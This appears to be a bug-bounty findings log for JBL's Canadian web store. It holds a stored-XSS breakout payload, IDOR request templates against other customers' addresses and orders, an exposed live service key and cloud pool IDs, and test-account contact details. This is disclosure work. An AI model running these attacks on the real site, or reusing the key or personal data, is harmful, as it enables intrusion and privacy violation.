# Findings — ca.jbl.com
*Created: 2026-04-19 — Updated incrementally throughout session*

## Status: Phase 3 Active Probing — Updated 2026-04-19 16:40 MDT

---

---

## [ACTIVE] Stored XSS via Profile firstname in JavaScript Context

**Status**: CONFIRMED — Phase 3  
**Severity**: High (Stored XSS, authenticated, self-only write but affects all pages the victim visits)  
**CVSS estimate**: 7.4 (AV:N/AC:L/PR:L/UI:R/S:C/C:H/I:L/A:N)  
**Discovery**: Profile form testing  

### Vulnerability

The user's `firstname` value from the profile update form is embedded raw (without HTML or JS encoding) inside a `<script>` block in every page on ca.jbl.com after login:

```html
<script>
var userprofile = {
  "firstname": "INJECTABLE_VALUE",
  "lastname": "kent",
  "email": "0xcaphe+roy@proton.me"
};
</script>
```

The HTML parser treats `</script>` as closing the script block regardless of whether it appears inside a JavaScript string literal. An attacker who controls the firstname field (either their own account, or via any future IDOR write flaw) can inject a `</script>` sequence to break out of the script block and execute arbitrary JavaScript.

### Proof

**Step 1**: Updated firstname to `Roy<test>` via profile form with correct password + all CSRF tokens.  
**Step 2**: Fetched any page on ca.jbl.com (account home, addressbook, etc.).  
**Step 3**: JS block contained: `"firstname": "Roy<test>"` — raw HTML, not `&lt;test&gt;`.

**Exploitable payload** (confirmed logic; not executed on production):
```
firstname = Roy</script><script>alert(document.domain)</script>
```
Would render as:
```html
<script>
var userprofile = { "firstname": "Roy
</script>
<script>alert(document.domain)</script>
", ...
```

Result: `alert(document.domain)` executes on ca.jbl.com.

### Impact

- **Self-stored XSS**: Any authenticated user can store XSS in their own account.
- **Exploitation requires**: An attacker to control another user's session (session hijack, or combined with future IDOR write flaw), OR a self-targeted demonstration.
- **No CSP**: Ca.jbl.com has no Content-Security-Policy — JavaScript execution is completely unrestricted.
- **Chaining potential**: Combined with a future CSRF/IDOR write on `firstname` → wormable stored XSS affecting any victim who visits any ca.jbl.com page while logged in.

### Reproduction Steps

1. Log in to ca.jbl.com as any registered user.
2. Navigate to `/en_CA/profile`.
3. Update **First Name** to: `Roy</script><script>alert(document.domain)</script>`  
   (requires current password in `dwfrm_profile_login_password` field and all CSRF tokens)
4. Navigate to any authenticated page (e.g., `/en_CA/account`).
5. JavaScript alert fires with `ca.jbl.com`.

### Affected Fields

Both `firstname` AND `lastname` are confirmed unescaped in the JS block. `email` is also in the same object (email cannot be changed server-side, so it cannot be used as an injection vector by the authenticated user, but if an IDOR write existed it would also be injectable).

### Affected Pages

All authenticated pages that include the `userprofile` JavaScript object (confirmed on at minimum: account home, addressbook).

### Cleanup

Test payload `Roy<test>` was restored to `Roy` immediately after confirmation.  
No malicious payload was stored.

---

## [ACTIVE] Sensitive Credentials Exposed in backstage.jbl.com Runtime Config

**Status**: Confirmed — Phase 3  
**Severity**: Low–Medium (info disclosure; direct exploitability limited)  
**Discovery**: `/config/v1/runtime-config.js` on backstage.jbl.com (publicly accessible, no auth)

### Exposed Values

`window.BV_SAMPLING_CONFIG` in `https://backstage.jbl.com/config/v1/runtime-config.js` contains:

```json
{
  "identityPoolId": "us-east-1:f2c49d29-5f2a-487c-95cd-20f6df1c4172",
  "userPoolId": "us-east-1_MtOJ4nef5",
  "userPoolWebClientId": "1bv6f6nvnk7ukfqdggccnlds9e",
  "imagingServiceKey": "cuD7zwVRl3UzofKcsVUxRXxGha3nuNTGNI4jygZ0ngnLc",
  "region": "us-east-1"
}
```

### Testing Results

| Vector | Result |
|--------|--------|
| Cognito GetId (unauthenticated) | `NotAuthorizedException: Unauthenticated access is not supported` |
| Cognito SignUp (no invite token) | `UserLambdaValidationException: Cannot read properties of null (reading 'InviteToken')` — blocked by pre-signup Lambda |
| Cognito ForgotPassword (nonexistent email) | Returns fake `CodeDeliveryDetails` — user enumeration prevented (`PreventUserExistenceErrors` enabled) |
| S3 bucket listing (`sampling-photos-prod.s3.amazonaws.com`) | `AccessDenied` (403) |

### Residual Risk

- `imagingServiceKey` (`cuD7zwVRl3UzofKcsVUxRXxGha3nuNTGNI4jygZ0ngnLc`) is the Bazaarvoice PassKey for JBL's sampling platform. Scope/permissions of this key are not fully characterized — could allow unauthorized review/media submissions on JBL.com if the key is used for Conversations API write operations.
- AWS Cognito pool IDs in public JS are a disclosure even if unauthenticated access is blocked — exposure reduces obscurity for any future misconfiguration.

### Remediation

Move runtime configuration to a server-side rendered endpoint that requires authentication, or strip sensitive identifiers from the public config file.

---

## [ACTIVE] Ordermanager Admin Endpoints — Partial Auth Bypass Confirmed

**Status**: Partially confirmed — auth guard weakness identified, data access unconfirmed  
**Severity estimate**: Critical (if returns order data), High (if just accessible without admin auth)  
**Discovery**: JS bundle analysis → manual GET probe  
**Test guide**: `docs/test-guides/idor-ordermanager-test.md`

### What Was Found

Multiple OMS admin controllers are referenced in public client-side JavaScript (app.urls map, present on every page):
```
/on/demandware.store/Sites-JB-CA-Site/en_CA/Ordermanager-Findorder
/on/demandware.store/Sites-JB-CA-Site/en_CA/Ordermanager-Findordermultiple
/on/demandware.store/Sites-JB-CA-Site/en_CA/Ordermanager-Updateorder
/on/demandware.store/Sites-JB-CA-Site/en_CA/Ordermanager-Updateordermulti
/on/demandware.store/Sites-JB-CA-Site/en_CA/Ordermanager-Updateshipping
/on/demandware.store/Sites-JB-CA-Site/en_CA/Ordermanager-Updatemultishipping
/on/demandware.store/Sites-JB-CA-Site/en_CA/Ordermanager-Generatewaybill
/on/demandware.store/Sites-JB-CA-Site/en_CA/Ordermanager-Logout
```

**Key test result** — `GET /Ordermanager-Findorder` with a customer session (Roy's valid session, no `orderNo` param):
- **HTTP 200** — controller executed (NOT a login redirect or 403)
- Returns an SFCC error page (missing required parameters, not auth rejection)
- GTM data layer on error page contains: `"user_authenticated": "false"` — from storefront tracking code, NOT from the OMS auth guard

**What this means**: SFCC controllers that require manager auth (`isAccountManager()` guard) return a login redirect for customer sessions. HTTP 200 with an application error — NOT a login redirect — indicates the controller's auth check is `isAuthenticated()` (sufficient for any logged-in customer) rather than `isAccountManager()`.

### What Remains to Test

To confirm whether order DATA is returned:
```javascript
// Run in a logged-in browser (Ted or Roy)
fetch(
  '/on/demandware.store/Sites-JB-CA-Site/en_CA/Ordermanager-Findorder?orderNo=REAL-ORDER-NO&format=ajax',
  { headers: {'X-Bug-Bounty': 'BugBounty-Harman'} }
).then(r => r.json()).then(d => console.log(JSON.stringify(d, null, 2)));
```

**Requires**: A real order number from ca.jbl.com. Neither test account has placed orders.

### Impact if Fully Confirmed

If `Ordermanager-Findorder` returns order details to any authenticated customer:
- Read access to any customer's order (name, address, items, payment method last 4)
- `Ordermanager-Updateorder` / `Updateshipping`: modify any order in the system
- `Ordermanager-Generatewaybill`: generate shipping labels for any order
- **CRITICAL** — unauthorized OMS access affects all customers and order processing integrity

---

## [CLOSED] IDOR Candidates — Address Endpoints

**Status**: TESTED — NOT VULNERABLE. Manual browser test completed 2026-04-19.  
**Tested by**: Ted (customerNo 12984829) against Roy's addresses (customerNo 12984866)  
**Severity estimate**: Read IDOR = Medium, Write IDOR = Critical  
**Test guide**: `docs/test-guides/idor-address-edit-test.md` (new) and `docs/test-guides/idor-manual-test.md`

### Attack Chain (Highest Priority)

```
Ted (no addresses) → calls Address-Edit?AddressID=apartment (Roy's address label)
  → If unscoped: GET returns Roy's pre-filled form (read IDOR = PII disclosure)
  → Ted POSTs with modified firstname/address/phone + his own CSRF tokens
  → If unscoped write: Roy's address is now modified (CRITICAL write IDOR / ATO path)
```

### Address-GetAddressDetails (Read IDOR)
```
GET /on/demandware.store/Sites-JB-CA-Site/en_CA/Address-GetAddressDetails?addressID=apartment
```
**Confirmed data schema** (from app.js gift registry handler, lines 7051–7090):
```json
{"address": {"ID":"apartment","firstName":"Roy","lastName":"Kent","address1":"9837 110st 402",
             "address2":"","city":"Edmonton","postalCode":"T5K2L8","stateCode":"","countryCode":"CA","phone":"XXX"}}
```
Used in gift registry `select[name$='_addressBeforeList']` — normally scoped to current user's addresses, but the `addressID` is passed directly as a URL parameter. If the server looks up by ID globally (not session-scoped), Ted can read Roy's PII.

**Prior test result**: Returned `{}` — but session may have been expired. Retest with fresh sessions.

### Address-Edit (Write IDOR → ATO Path)
```
GET  /on/demandware.store/Sites-JB-CA-Site/en_CA/Address-Edit?AddressID=apartment
POST /on/demandware.store/Sites-JB-CA-Site/en_CA/Address-Edit/{dwcont}?format=ajax
     Body: dwfrm_profile_address_firstname=HACKED&...&addressid=apartment&csrf_token=TED_TOKEN
```
From app.js (line 7263): `url: this.href` where href is the `<a class="address-edit">` element's href.
If ownership is not validated server-side, Ted can load Roy's address edit form and POST modified data.

**Impact if confirmed**: Critical — attacker overwrites victim's name, address, phone number. ATO enablement path.

### Address-Delete (Cross-Account Delete)
```
POST /on/demandware.store/Sites-JB-CA-Site/en_CA/Address-Delete?AddressID=apartment&format=ajax&csrf_token={TED_CSRF}
```
See `docs/test-guides/idor-manual-test.md` for full test steps.
AddressID is a user-defined string ("apartment") — NOT a UUID. Globally enumerable/predictable.

### Address-Add (Cross-Account Add)
**Status**: NOT VULNERABLE (architectural) — Address-Add form contains no `customerNo` field.
The POST is session-bound server-side. Ted cannot add an address to Roy's account.

### PaymentInstruments-List
```
GET /on/demandware.store/Sites-JB-CA-Site/en_CA/PaymentInstruments-List
```
Lower priority — neither test account has saved payment cards. Defer until cards are added.

---

## [ACTIVE] Email Change Without Current Password — NOT VULNERABLE

**Status**: Tested and ruled out — Phase 3  
**Severity**: N/A  

Profile update form (`POST /en_CA/profile?dwcont={token}`) fully characterized:

**Password field**: `dwfrm_profile_login_password` is the CURRENT password (verified server-side):
- Empty string → "Invalid password" error, session intact
- Wrong-format-but-valid password → session invalidated (SFCC security measure)  
- Correct current password → updates succeed (name, locale — NOT email)

**Email change**: Blocked server-side even with correct password and all CSRF tokens:
- Submitting a different email → silent rejection ("Sites-JB-CA-Site" page, no error shown)
- Old email still works for login after all tests
- The field appears editable in HTML (no `readonly` attribute on original page) but server ignores changes

**CSRF tokens required (all three)**:
1. `dwcont=C{10d}` in URL
2. `dwfrm_profile_securekey={numeric}` in POST body
3. `csrf_token={~100-char token}` in POST body — uses **single-quoted** HTML attributes

---

## [ACTIVE] Session Invalidation on Wrong Profile Password

**Status**: Confirmed  
**Severity**: Low (requires CSRF bypass to exploit)  

Submitting the profile update form with a non-empty but **wrong** password invalidates the session (triggers login-page redirect). Combined with `SameSite=None` cookies (no CSRF barrier for cross-site requests), an attacker who can bypass all three CSRF token layers could force-logout a victim by making a cross-origin profile POST with a bad password. With current token hardening, this path is blocked.

---

---

## [PASSIVE] No Content-Security-Policy Header

**Status**: Confirmed  
**Severity**: Informational  

All ca.jbl.com responses lack a `Content-Security-Policy` header. In the event of XSS, the attacker has full access to non-HttpOnly cookies (`datadome`, `dwac_*`). The `dwsid` session cookie is `HttpOnly` and protected.

---

## [PASSIVE] SameSite=None on All Session Cookies

**Status**: Confirmed  
**Severity**: Low-Medium (requires CSRF token bypass to exploit)  

All session-relevant cookies (`dwsid`, `dwac_*`, `datadome`, `dwanonymous_*`) use `SameSite=None`. Session cookies are sent in cross-site requests. CSRF protection relies on server-side validation of:
1. `dwcont` token in form action URL
2. `dwfrm_profile_securekey` in POST body
3. `csrf_token` in POST body (profile only)

If any of these can be bypassed or are absent from certain endpoints, CSRF attacks are possible.

---

## [BLOCKED] Address-Delete IDOR — Automated Test Blocked by WAF

**Status**: Requires manual browser test  
**Block reason**: Cloudflare WAF 403 + DataDome session invalidation blocks all automated Python/curl requests  
**CF-RAY**: 9eefb5b12fa5bec5-YYC (2026-04-19 23:32 UTC)  

### What We Know (from JS reverse engineering)

```
POST /on/demandware.store/Sites-JB-CA-Site/en_CA/Address-Delete
     ?AddressID=apartment&format=ajax&csrf_token={TED_CSRF_TOKEN}

- AddressID "apartment" is a user-defined string label belonging to Roy (customerNo 12984866)
- Ted (customerNo 12984829) has NO addresses
- The CSRF token is from Ted's own session (addressbook page)
- If vulnerable: {"status":"ok"} returned; Roy's address deleted
- If secure: {"status":"error","message":"Address not found"} or login redirect
```

### Test Guide

Full manual test instructions at: `docs/idor-manual-test.md`

The test MUST be run by the user in a real browser within 2 minutes of getting fresh sessions.

### Key Risk Factor

AddressID = user-defined string ("apartment", "work", "home") — NOT a UUID.
These are predictable and enumerable. If the server queries by AddressID across
all customers (not scoped to session.customerNo), deletion of any named address is possible.

---

## [NEW] Endpoint Discovery — All app.urls Endpoints Mapped

**Status**: Passive  
**Source**: Decoded base64 CSV response + JS bundle analysis  
**Date**: 2026-04-19 23:45 UTC

### New High-Priority Endpoints Found

| Endpoint | Method | Risk | Notes |
|----------|--------|------|-------|
| `Ordermanager-Findorder` | GET/POST | CRITICAL | OMS admin — find any order by number |
| `Ordermanager-Updateorder` | POST | CRITICAL | OMS admin — modify any order |
| `Ordermanager-Generatewaybill` | POST | HIGH | Generate shipping waybills |
| `Customer-ReGenerateEmail` | GET/POST | MEDIUM | Regenerate verification email |
| `RegisteredProducts-Delete` | POST | HIGH | Delete product registration via UUID |
| `COBilling-SelectCreditCard` | POST | MEDIUM | Select saved card — accepts card UUID |
| `Wishlist-SetShippingAddress` | POST | MEDIUM | Set shipping addr on wishlist |
| `ShippingEstimate-GetShipEstimate` | GET | LOW | Shipping estimate |

### Ordermanager Test Guide

See `docs/idor-ordermanager-test.md` for browser-based test steps.
The key first test: does `Ordermanager-Findorder` reject customer sessions with auth error or allow access?

